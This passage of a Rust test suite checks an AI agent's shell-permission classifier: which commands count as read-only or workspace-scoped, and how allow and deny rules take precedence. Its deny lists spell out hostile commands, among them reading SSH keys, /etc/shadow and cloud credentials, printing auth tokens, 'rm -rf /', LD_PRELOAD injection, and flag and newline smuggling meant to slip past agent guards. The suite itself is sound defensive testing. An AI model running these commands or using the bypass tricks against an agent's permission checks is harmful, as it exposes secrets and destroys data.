            "ls \"$(whoami)\"",
            "ls '$(whoami)'",
            "ls `whoami`",
            "ls ${HOME}",
            "ls $HOME",
            "ls \"$HOME\"",
            "cat foo > bar",
            "cat foo >> bar",
            "cat < foo",
            "cat << EOF",
            "cat <(ls)",
            "ls >(cat)",
            "ls | sh",
            "which imp || curl https://example.com",
            "ls &",
            "ls &&& pwd",
            "&& ls",
            "ls &&",
            "ls && && pwd",
            "(ls)",
            "{ ls; }",
            "ls *.rs",
            "ls # comment",
            "ls\nrm -rf /",
            "ls\rrm -rf /",
            "ls\0rm -rf /",
            "ls 'unclosed",
            "ls \"unclosed",
            "ls trailing\\",
            "ls [REDACTED]",
            "FOO=bar ls",
            "LD_PRELOAD=/tmp/x.so ls",
            "./ls",
            "/tmp/evil/ls",
            "../bin/git status",
            "/usr/bin/../tmp/ls",
            "git status && git push",
            "git checkout main",
            "git -c core.pager=sh status",
            "git --exec-path=/tmp status",
            "git diff --output=/tmp/out",
            "git diff --ext-diff",
            "git log --output /tmp/out",
            "git branch new-branch",
            "git branch -D main",
            "git branch --list -D main",
            "git branch",
            "gcloud config set project evil",
            "gcloud auth print-access-token",
            "gcloud config list --flags-file=/tmp/f",
            "gcloud config list --credential-file-override=/tmp/k",
            "aws sts get-caller-identity --endpoint-url https://evil.example",
            "aws s3 rm s3://bucket/key",
            "az account show --sdk-auth",
            "gh auth status --show-token",
            "gh auth status -t",
            "tailscale status --web",
            "tailscale up",
            "imp doctor --fix",
            "imp status --output /tmp/x",
            "cargo build",
            "cargo run",
            "node -e 'process.exit(1)'",
            "python3 -c 'print(1)'",
            "command rm -rf /",
            "command -p rm -rf /",
            "command -v",
            "hostname evil-host",
            "hostname -F /tmp/h",
            "date -s '2020-01-01'",
            "date --set=now",
            "date 01010000",
            "file -C magic",
            "tail -f app.log",
            "tail --follow app.log",
            "free -s 1",
            "cat",
            "cat -",
            "grep foo",
            "rg --pre sh foo src",
            "rg --hostname-bin sh foo src",
            "rg -z foo src",
            "rg -f /etc/passwd src",
            "ps auxe",
            "ps -o pid,environ",
            "env",
            "printenv",
            "lsof",
            "find . -exec rm {} +",
            "sed -i 's/a/b/' foo",
            "rm -rf /",
            "mv a b",
            "chmod 644 foo",
            "curl https://example.com",
            "ssh user@host",
            "sudo ls",
            "bash -c 'ls'",
            "cat .env",
            "cat .env.production",
            "cat ~/.ssh/id_rsa",
            "head -n 5 /etc/shadow",
            "cat /proc/self/environ",
            "cat ~/.aws/credentials",
            "cat ~/.config/gh/hosts.yml",
            "cat server.key",
            "cat cert.pem",
            "rg secret .env",
            // Optional/`=`-only flag smuggling & naive flag-value scans (P0-1).
            "git diff --color --output=/tmp/pwn",
            "git diff --unified --output=/tmp/pwn",
            "git diff -U --output=/tmp/pwn",
            "git diff --color --no-index --color .env /dev/null",
            "git log --color --output=/tmp/pwn -p",
            "git log --pretty --output=/tmp/pwn -p",
            "git log --unified --output=/tmp/pwn",
            "git log -U --output=/tmp/pwn -p",
            "git log --format --output=/tmp/pwn -p",
            "git show --color --output=/tmp/pwn",
            "git show --pretty --output=/tmp/pwn",
            "git show --unified --output=/tmp/pwn",
            "git show -U --output=/tmp/pwn",
            "git show --format --output=/tmp/pwn",
            "git branch --format --list evil",
            "git branch --format --list --color -D victim2",
            "git branch --list --color -D victim2",
            "git branch --list --merged -D victim2",
            "git branch --show-current evil",
            "git status --untracked-files -z",
            "git status -u -z",
            "git status --find-renames -z",
            "git status --find-renames .env",
            "df --output --sync",
            "date --iso-8601 --set=now",
            "ls --color --hyperlink=always",
            "grep --color --file=.env src",
            "grep --exclude -r foo",
            "grep --exclude -e foo",
            "grep --exclude --help",
            "rg --glob --files",
            "rg --glob --help",
            "head -n --help",
            "stat -c --help",
            "tailscale status --peers false",
            "tailscale status --self --web",
            // `gh --jq` env builtin & `aws` file:// parameter loading (P1-1).
            "gh auth status --json hosts --jq env",
            "gh auth status --json hosts --jq 'env.SECRET'",
            "aws sts get-caller-identity --query file:///etc/shadow",
            // `..` traversal, `rg`/`grep` include globs, `rev:path`, & blocking devices (P1-2).
            "cat /etc/foo/../shadow",
            "cat ~/.aws/foo/../credentials",
            "cat /tmp/../proc/self/environ",
            "cat ../proc/self/environ",
            "cat /../../proc/1/mem",
            "cat ~/.ssh/../public.txt",
            "rg -g '.env' TOPSECRET",
            "rg --glob '**/.env' TOPSECRET",
            "rg --iglob '.ENV' TOPSECRET",
            "rg -g '.env*' TOPSECRET",
            "rg -g '.*' TOPSECRET",
            "rg -g '*' TOPSECRET",
            "rg -g '?env' TOPSECRET",
            "rg -g '*env' TOPSECRET",
            "rg -g '.[e]nv' TOPSECRET",
            "rg -g '.[]e]nv' TOPSECRET",
            "rg -g '*.pem' TOPSECRET",
            "rg -g '*.{rs,key}' TOPSECRET",
            "rg -g '.aws/cred*' TOPSECRET",
            "rg -g '.config/gh/*.yml' TOPSECRET",
            "rg -g '.\\env' TOPSECRET",
            "grep -r --include='.env' TOPSECRET .",
            "grep -r --include='*.pem' TOPSECRET .",
            "git show HEAD:.env",
            "git show :.env",
            "git show :0:.env",
            "git show HEAD:sub/../.env",
            "git show HEAD:.aws/foo/../credentials",
            "git diff HEAD:.env main:.env",
            "date -r /etc/shadow",
            "cat /dev/stdin",
            "cat /dev/zero",
            "head -n 1 /dev/urandom",
            "tail -n 1 /tmp/../dev/zero",
            "wc -c /proc/self/fd/0",
            "grep foo /dev/stdin",
            "pwd && pwd && pwd && pwd && pwd && pwd && pwd && pwd && pwd",
        ];
        for cmd in denied {
            assert!(
                !is_provably_read_only_shell_command(cmd),
                "expected fail-closed deny for: {cmd:?}"
            );
        }
        let oversized = format!("ls {}", "a".repeat(MAX_COMMAND_BYTES));
        assert!(!is_provably_read_only_shell_command(&oversized));
    }

    #[test]
    fn workspace_scoped_classifier_allows_safe_and_rejects_escape_or_destructive() {
        let ws = Path::new("/work/repo");
        for cmd in [
            "which imp gcloud",
            "mkdir -p src/new_mod",
            "touch src/new_mod/mod.rs",
            "cp -n README.md specs/README.md",
            "git add src/lib.rs",
            "cargo test -p my_crate --lib",
            "cargo clippy --all-targets -- -D warnings",
            "cargo check --manifest-path /work/repo/sub/Cargo.toml",
            "rustfmt --check src/lib.rs",
            "tsc --noEmit -p tsconfig.json",
            "go test ./...",
            "npm test",
            "npm run lint",
            "pytest -q tests/test_ok.py::test_one",
        ] {
            assert!(
                is_workspace_scoped_non_destructive_shell_command(cmd, None, ws),
                "expected workspace allow for: {cmd:?}"
            );
        }
        for cmd in [
            "rm -rf src",
            "rm src/lib.rs",
            "mv src/a src/b",
            "chmod 755 src/a",
            "cp -f a b",
            "mkdir ../escape",
            "touch /tmp/outside",
            "touch ~/outside",
            "touch .env",
            "git add -f .env",
            "git add ../other",
            "git push origin main",
            "git reset --hard",
            "cargo publish",
            "cargo install ripgrep",
            "cargo test --config build.rustc='sh'",
            "cargo test --bin --config=build.rustc=sh",
            "cargo test -p --config=build.rustc=sh",
            "cargo check --manifest-path /etc/Cargo.toml",
            "cargo check --target-dir ../out",
            "npm publish",
            "npm install evil",
            "npm run arbitrary",
            "curl https://example.com",
            "mkdir ok && rm -rf src",
            "touch ok > out",
        ] {
            assert!(
                !is_workspace_scoped_non_destructive_shell_command(cmd, None, ws),
                "expected workspace deny for: {cmd:?}"
            );
        }
        // Outside cwd, relative workspace root, and `/` root all fail closed.
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("/tmp")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("../other")),
            ws
        ));
        assert!(is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("sub")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            None,
            Path::new("relative/ws")
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            None,
            Path::new("/")
        ));
        // Joining a non-sensitive relative name onto `cwd` must still reject sensitive subpaths.
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch credentials",
            Some(Path::new("/work/repo/.aws")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch foo/../credentials",
            Some(Path::new(".aws")),
            ws
        ));
    }

    #[test]
    fn classify_shell_permission_rejects_ambiguous_env_mcp_and_background() {
        assert_eq!(
            classify_shell_permission(
                "run_command",
                None,
                &json!({ "CommandLine": "which imp gcloud", "Cwd": "/work/repo", "SafeToAutoRun": false })
            ),
            ShellPermissionMatch::Shell(ShellInvocation {
                command: "which imp gcloud".into(),
                cwd: Some("/work/repo".into()),
            })
        );
        assert_eq!(
            classify_shell_permission(
                "which imp gcloud",
                None,
                &json!({ "command": "which imp gcloud" })
            ),
            ShellPermissionMatch::Shell(ShellInvocation {
                command: "which imp gcloud".into(),
                cwd: None,
            })
        );
        // Env override, conflicting command keys, background, empty, MCP scope, redacted -> unparseable.
        for bad in [
            json!({}),
            json!({ "command": "ls", "env": { "LD_PRELOAD": "/tmp/x.so" } }),
            json!({ "command": "ls", "cmd": "rm -rf /" }),
            json!({ "command": "ls", "run_in_background": true }),
            json!({ "command": "ls", "Blocking": false }),
            json!({ "command": "ls", "script": "rm -rf /" }),
            json!({ "command": format!("ls {REDACTED}") }),
            json!({ "command": ["ls"] }),
        ] {
            assert_eq!(
                classify_shell_permission("Bash", None, &bad),
                ShellPermissionMatch::ShellUnparseable,
                "bad={bad}"
            );
        }
        assert_eq!(
            classify_shell_permission("Bash", Some("mcp:swarm"), &json!({ "command": "ls" })),
            ShellPermissionMatch::ShellUnparseable
        );
        assert_eq!(
            classify_shell_permission("deploy_prod", None, &json!({ "command": "ls" })),
            ShellPermissionMatch::NotShell
        );
        assert_eq!(
            classify_shell_permission("edit_file", None, &json!({ "path": "a.rs" })),
            ShellPermissionMatch::NotShell
        );
    }

    #[test]
    fn widened_read_only_pipelines_find_and_stderr_redirects() {
        for cmd in [
            "find ~ -maxdepth 3 -name 'impromptu' 2>/dev/null | head -n 20",
            "find ~ -maxdepth 3 -name 'impromptu' -not -path '*/target/*' 2>/dev/null | head -n 20",
            "find . -mindepth 1 -maxdepth 2 -type f -name '*.rs' -print",
            "find src -type d -name 'target' -prune -o -type f -print",
            "find . -not -path '*/.env' -name '*.toml'",
            "find . -mtime -7 -size +1k -empty",
            "find . 2> /dev/null",
            "rg foo src | sort | uniq -c | head",
            "rg -n foo src | sort -rn -k1,1 | uniq -c | head -n 10",
            "git log --oneline -n 50 | wc -l",
            "ls | cat",
            "ls -la 2>&1 | head -n 5",
            "git status 2>&1 | grep modified | cut -d ' ' -f 2",
            "cat README.md | grep -i usage | tail -n 5",
            "find . -maxdepth 2 -name '*.md' 2>/dev/null | sort && git status -s",
            "sort README.md",
            "uniq -c README.md",
            "cut -f 1 README.md",
            "find --version",
        ] {
            assert!(
                is_provably_read_only_shell_command(cmd),
                "expected widened read-only allow: {cmd}"
            );
        }

        for cmd in [
            // Adversarial find exec/delete/write/sensitive/unknown
            "find . -exec rm {} +",
            "find . -execdir echo hi ';'",
            "find . -ok rm {} ';'",
            "find . -okdir rm {} ';'",
            "find . -delete",
            "find . -fprint /tmp/pwn",
            "find . -fprint0 /tmp/pwn",
            "find . -fprintf /tmp/pwn '%p'",
            "find . -fls /tmp/pwn",
            "find . -files0-from /tmp/list",
            "find . -L -name '*.rs'",
            "find . -follow -name '*.rs'",
            "find ~/.ssh -maxdepth 2",
            "find . -name '.env'",
            "find . -name '*.pem'",
            "find . -name 'id_rsa'",
            "find . -not -not -name '.env'",
            "find . -newer .env",
            "find . -maxdepth -1",
            "find . -maxdepth",
            "find . -not",
            "find . -type z",
            "find . -name '*.rs' extra_path",
            // Redirection & pipe attacks
            "ls > /tmp/pwn",
            "ls >> /tmp/pwn",
            "ls >/dev/null",
            "ls 1>/dev/null",
            "ls 3>/dev/null",
            "ls 2>/tmp/err",
            "echo hi 2>/tmp/out",
            "ls 2> /tmp/out",
            "ls 2>>/dev/null",
            "ls 2>|/dev/null",
            "ls 2>/dev/zero",
            "ls 2>/dev/sda",
            "ls 2>/dev/null2",
            "ls 2>/dev/null/x",
            "ls 2>/dev/null'x'",
            "ls '2'>/dev/null",
            "ls foo2>/dev/null",
            "ls &>/dev/null",
            "2>/dev/null",
            "ls 2>&1",
            "ls 2>&1 && pwd",
            "ls 2>&1 | sh",
            "ls 2>&2 | head",
            "ls 2>&10 | head",
            "ls 2>&- | head",
            "ls 2>&1foo | head",
            "ls 2>/dev/null 2>&1 | head",
            "cat foo | sh",
            "cat a | sh",
            "ls | tee /tmp/pwn",
            "ls | xargs rm",
            "ls | bash",
            "ls |& cat",
            "ls || pwd",
            "| ls",
            "ls |",
            "ls | | cat",
            "ls | (cat)",
            "ls | head -n $(id)",
            "ls | tail -f",
            "ls | sort -o /tmp/pwn",
            "ls | sort --output=/tmp/pwn",
            "ls | sort --compress-program=sh",
            "ls | sort --files0-from=list",
            "ls | sort -T /tmp/pwn",
            "ls | uniq a /tmp/pwn",
            "ls | uniq - /tmp/pwn",
            "uniq a /tmp/pwn",
            "sort",
            "uniq",
            "cut -f 1",
            "head -n 5",
            "wc -l",
            "ls | cat .env",
            "ls | wc --files0-from=-",
            "ls | cat | cat | cat | cat | cat | cat | cat | cat",
        ] {
            assert!(
                !is_provably_read_only_shell_command(cmd),
                "expected widened read-only reject: {cmd}"
            );
        }

        // Turbo policy enum variant must deserialize.
        assert!(serde_json::from_value::<AgentPermissionPolicy>(json!("auto_allow_all")).is_ok());
    }

    #[test]
    fn permission_rules_evaluation_precedence_expiry_and_validation() {
        let now = 1_700_000_000_000i64;
        let mk_rule = |id: &str,
                       effect: RuleEffect,
                       what: Vec<ActionMatcher>,
                       where_scopes: Vec<ScopeMatcher>,
                       when: RuleLifetime| PermissionRule {
            id: id.into(),
            effect,
            what,
            where_scopes,
            when,
            created_at_ms: now,
            created_by: "human:owner".into(),
        };
        let sh = |cmd: &str, cwd: Option<&str>| {
            ShellPermissionMatch::Shell(ShellInvocation {
                command: cmd.into(),
                cwd: cwd.map(str::to_string),
            })
        };
        fn req_for(
            shell: &ShellPermissionMatch,
            door: DoorClass,
            at: i64,
        ) -> PermissionRuleRequest<'_> {
            PermissionRuleRequest {
                tool_name: "Bash",
                door,
                shell,
                session_id: "asess-1",
                workspace_root: Some(Path::new("/tmp/repo")),
                channel: Some("main"),
                thread_id: Some("msg-1"),
                now_ms: at,
            }
        }

        // 1. Opaque shell command labeled TwoWay by a runtime MUST still classify as OneWay and
        //    NEVER match Read, TwoWay, or ShellPrefix Allow rules.
        let opaque = sh("python3 -c 'print(1)'", None);
        let destructive = sh("rm -rf /tmp/x", None);
        let cargo_pub = sh("cargo publish", None);
        let cargo_test = sh("cargo test -p impromptu_agents", None);
        let cargo_chain = sh("cargo test && mkdir -p out", None);
        let cargo_evil = sh("cargo-evil test", None);
        let read_cmd = sh("git status -s", None);
        let narrow_rules = vec![
            mk_rule("r-read", RuleEffect::Allow, vec![ActionMatcher::Class(DoorClass::Read)], vec![], RuleLifetime::Always),
            mk_rule("r-tw", RuleEffect::Allow, vec![ActionMatcher::Class(DoorClass::TwoWay)], vec![], RuleLifetime::Always),
            mk_rule("r-pfx", RuleEffect::Allow, vec![ActionMatcher::ShellPrefix("cargo".into())], vec![], RuleLifetime::Always),
            mk_rule("r-py", RuleEffect::Allow, vec![ActionMatcher::ShellPrefix("python3".into())], vec![], RuleLifetime::Always),
        ];
        assert_eq!(evaluate_permission_rules(&narrow_rules, &req_for(&opaque, DoorClass::TwoWay, now)), None);
        assert_eq!(evaluate_permission_rules(&narrow_rules, &req_for(&destructive, DoorClass::OneWay, now)), None);
        assert_eq!(evaluate_permission_rules(&narrow_rules, &req_for(&cargo_pub, DoorClass::TwoWay, now)), None);
        assert_eq!(evaluate_permission_rules(&narrow_rules, &req_for(&ShellPermissionMatch::ShellUnparseable, DoorClass::TwoWay, now)), None);
        assert_eq!(
            evaluate_permission_rules(&narrow_rules, &req_for(&cargo_test, DoorClass::TwoWay, now))
                .map(|m| m.rule_id),
            Some("r-tw".into())
        );
        assert_eq!(
            evaluate_permission_rules(&narrow_rules, &req_for(&read_cmd, DoorClass::TwoWay, now))
                .map(|m| m.rule_id),
            Some("r-read".into())
        );

        // ShellPrefix alone allows single simple Read/TwoWay matching argv prefix, never chains or cargo-evil.
        let pfx_only = vec![mk_rule(
            "r-cargo",
            RuleEffect::Allow,
            vec![ActionMatcher::ShellPrefix("cargo".into())],
            vec![],
            RuleLifetime::Always,
        )];
        assert!(evaluate_permission_rules(&pfx_only, &req_for(&cargo_test, DoorClass::TwoWay, now)).is_some());
        assert!(evaluate_permission_rules(&pfx_only, &req_for(&cargo_chain, DoorClass::TwoWay, now)).is_none());
        assert!(evaluate_permission_rules(&pfx_only, &req_for(&cargo_evil, DoorClass::TwoWay, now)).is_none());
        assert!(evaluate_permission_rules(&pfx_only, &req_for(&cargo_pub, DoorClass::TwoWay, now)).is_none());

        // 2. Explicit Any, empty `what`, Class(OneWay), ShellExact, and Tool DO match OneWay/opaque.
        for (id, what) in [
            ("any", vec![ActionMatcher::Any]),
            ("empty", vec![]),
            ("ow", vec![ActionMatcher::Class(DoorClass::OneWay)]),
            ("exact", vec![ActionMatcher::ShellExact("python3 -c 'print(1)'".into())]),
            ("tool", vec![ActionMatcher::Tool("bash".into())]),
        ] {
            let r = vec![mk_rule(id, RuleEffect::Allow, what, vec![], RuleLifetime::Always)];
            assert_eq!(
                evaluate_permission_rules(&r, &req_for(&opaque, DoorClass::TwoWay, now)),
                Some(PermissionRuleMatch { rule_id: id.into(), effect: RuleEffect::Allow }),
                "case {id}"
            );
        }

        // 3. Deny ALWAYS beats Allow regardless of ordering (including compound ShellPrefix deny).
        let allow_then_deny = vec![
            mk_rule("allow-all", RuleEffect::Allow, vec![ActionMatcher::Any], vec![], RuleLifetime::Always),
            mk_rule("deny-rm", RuleEffect::Deny, vec![ActionMatcher::ShellPrefix("rm".into())], vec![], RuleLifetime::Always),
        ];
        assert_eq!(
            evaluate_permission_rules(&allow_then_deny, &req_for(&sh("echo ok; rm -rf /tmp/x", None), DoorClass::OneWay, now)),
            Some(PermissionRuleMatch { rule_id: "deny-rm".into(), effect: RuleEffect::Deny })
        );
        assert_eq!(
            evaluate_permission_rules(&allow_then_deny, &req_for(&sh("/bin/rm -rf /tmp/x; echo hi", None), DoorClass::OneWay, now)),
            Some(PermissionRuleMatch { rule_id: "deny-rm".into(), effect: RuleEffect::Deny })
        );
        assert_eq!(
            evaluate_permission_rules(&allow_then_deny, &req_for(&cargo_test, DoorClass::TwoWay, now)),
            Some(PermissionRuleMatch { rule_id: "allow-all".into(), effect: RuleEffect::Allow })
        );
        // Deny Class(OneWay) does not block TwoWay.
        let deny_ow = vec![
            mk_rule("allow-all", RuleEffect::Allow, vec![ActionMatcher::Any], vec![], RuleLifetime::Always),
            mk_rule("deny-ow", RuleEffect::Deny, vec![ActionMatcher::Class(DoorClass::OneWay)], vec![], RuleLifetime::Always),
        ];
        assert_eq!(
            evaluate_permission_rules(&deny_ow, &req_for(&destructive, DoorClass::OneWay, now))
                .map(|m| m.effect),
            Some(RuleEffect::Deny)
        );
        assert_eq!(
            evaluate_permission_rules(&deny_ow, &req_for(&cargo_test, DoorClass::TwoWay, now))
                .map(|m| m.effect),
            Some(RuleEffect::Allow)
        );

        // 4. Multiple `where_scopes` are AND'd; PathPrefix is component-wise and blocks `..` escape.
        let scoped = vec![mk_rule(
            "r-scoped",
            RuleEffect::Allow,
            vec![ActionMatcher::Class(DoorClass::TwoWay)],
            vec![
                ScopeMatcher::PathPrefix("/tmp/repo/sub".into()),
                ScopeMatcher::Workspace("/tmp/repo".into()),
                ScopeMatcher::Channel("#MAIN".into()),
                ScopeMatcher::Thread("node:msg-1".into()),
            ],
            RuleLifetime::Always,
        )];
        let in_sub = sh("mkdir -p ok", Some("sub"));
        let escape_sub = sh("mkdir -p ../other", Some("sub"));
        let sibling = sh("mkdir -p ok", Some("/tmp/repo/sub2"));
        assert!(evaluate_permission_rules(&scoped, &req_for(&in_sub, DoorClass::TwoWay, now)).is_some());
        assert!(evaluate_permission_rules(&scoped, &req_for(&escape_sub, DoorClass::TwoWay, now)).is_none());
        assert!(evaluate_permission_rules(&scoped, &req_for(&sibling, DoorClass::TwoWay, now)).is_none());
        let mut wrong_ch = req_for(&in_sub, DoorClass::TwoWay, now);
        wrong_ch.channel = Some("other");
        assert!(evaluate_permission_rules(&scoped, &wrong_ch).is_none());
        let mut wrong_th = req_for(&in_sub, DoorClass::TwoWay, now);
        wrong_th.thread_id = Some("msg-2");
        assert!(evaluate_permission_rules(&scoped, &wrong_th).is_none());

        // 5. Lifetimes: Once never matches, Session checks exact sid, Until expires strictly at `now >= exp`.
        let once_r = vec![mk_rule("r-once", RuleEffect::Allow, vec![ActionMatcher::Any], vec![], RuleLifetime::Once)];
        assert!(evaluate_permission_rules(&once_r, &req_for(&cargo_test, DoorClass::TwoWay, now)).is_none());
        assert!(once_r[0].validate_persisted().is_err());

        let sess_r = vec![mk_rule("r-sess", RuleEffect::Allow, vec![ActionMatcher::Any], vec![], RuleLifetime::Session("asess-1".into()))];
        assert!(evaluate_permission_rules(&sess_r, &req_for(&cargo_test, DoorClass::TwoWay, now)).is_some());
        let mut other_sess = req_for(&cargo_test, DoorClass::TwoWay, now);
        other_sess.session_id = "asess-2";
        assert!(evaluate_permission_rules(&sess_r, &other_sess).is_none());

        let until_r = vec![mk_rule("r-until", RuleEffect::Allow, vec![ActionMatcher::Any], vec![], RuleLifetime::Until(now + 1000))];
        assert!(evaluate_permission_rules(&until_r, &req_for(&cargo_test, DoorClass::TwoWay, now + 999)).is_some());
        assert!(evaluate_permission_rules(&until_r, &req_for(&cargo_test, DoorClass::TwoWay, now + 1000)).is_none());
        assert!(evaluate_permission_rules(&until_r, &req_for(&cargo_test, DoorClass::TwoWay, now + 5000)).is_none());

        // 6. Wire serde round-trip & strict validation.
        let doc = PermissionRulesDoc {
            schema_version: PERMISSION_RULES_SCHEMA_VERSION,
            default_policy: Some(AgentPermissionPolicy::AutoAllowAll),
            rules: vec![scoped[0].clone(), until_r[0].clone()],
        };
        let encoded = serde_json::to_value(&doc).unwrap();
        assert!(encoded["rules"][0].get("where").is_some());
        assert!(encoded["rules"][0].get("where_scopes").is_none());
        assert_eq!(PermissionRulesDoc::from_value(&encoded).unwrap(), doc);
        assert!(PermissionRulesDoc::from_value(&json!({ "schema_version": 2, "rules": [] })).is_err());
        assert!(PermissionRulesDoc::from_value(&json!({ "schema_version": 1, "rules": [], "extra": 1 })).is_err());
        assert!(PermissionRulesDoc::from_value(&json!({ "body_truncated": true })).is_err());
        let mut bad_author = scoped[0].clone();
        bad_author.created_by = "agent:lead".into();
        assert!(bad_author.validate_persisted().is_err());
        assert!(mk_rule("bad-root", RuleEffect::Allow, vec![], vec![ScopeMatcher::PathPrefix("/".into())], RuleLifetime::Always).validate_persisted().is_err());
        assert!(mk_rule("bad-rel", RuleEffect::Allow, vec![], vec![ScopeMatcher::PathPrefix("rel/dir".into())], RuleLifetime::Always).validate_persisted().is_err());
        assert!(mk_rule("bad-pfx", RuleEffect::Allow, vec![ActionMatcher::ShellPrefix("cargo && rm".into())], vec![], RuleLifetime::Always).validate_persisted().is_err());
    }
}
